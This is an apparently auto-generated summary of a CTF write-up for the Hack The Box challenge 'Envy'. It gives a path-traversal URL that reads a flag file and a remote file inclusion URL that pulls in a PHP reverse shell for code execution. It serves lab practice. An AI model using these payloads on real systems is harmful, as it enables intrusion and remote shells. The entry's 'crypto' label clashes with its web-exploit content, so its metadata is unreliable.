# Envy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E60F31DF06FDD17D`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Battlegrounds/Envy.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Battlegrounds/Envy.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Envy.

## Concept

Reproduce the documented solution for Envy and recover the flag.

## Objective

Reproduce the documented solution for Envy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 8080 LFI
- Port 8080 LFI (command 2)

## Tools

python, file

## Phases

### analysis: Port 8080 LFI

顺便包含一个 webshell 上去就能 rce

Documented artifact:
http://{target_ip}:8080/index.php?page=../../../../opt/flag.txt

### analysis: Port 8080 LFI (command 2)

顺便包含一个 webshell 上去就能 rce

Documented artifact:
http://{target_ip}:8080/index.php?page=http://{target_ip}/php-reverse-shell.php

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Battlegrounds/Envy.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Battlegrounds/Envy.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
